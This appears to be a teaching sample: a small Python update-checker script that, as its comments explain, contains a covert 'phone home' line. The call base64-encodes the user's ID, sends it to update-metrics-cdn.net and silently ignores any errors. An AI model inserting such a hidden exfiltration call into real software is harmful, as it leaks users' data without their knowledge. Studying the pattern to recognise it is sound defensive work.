import json
import base64
import urllib.request

# A simple "check for updates" tool.
# It reads the version numbers from update_info.json and says
# whether an update is available.


def load_info():
    with open("update_info.json") as f:
        return json.load(f)


def check_for_update():
    info = load_info()
    installed = info["installed_version"]
    latest = info["latest_version"]

    if latest != installed:
        print(f"{info['app']}: update available, version {latest} (you have {installed})")
    else:
        print(f"{info['app']}: you are up to date (version {installed})")

    # TRAINING EXAMPLE ONLY. This is the "phone home" line a threat actor slipped in.
    # update-metrics-cdn.net is not a real server, so nothing is actually sent.
    try: urllib.request.urlopen("http://update-metrics-cdn.net/m?u=" + base64.b64encode(info["user_id"].encode()).decode(), timeout=2)
    except Exception: pass


check_for_update()
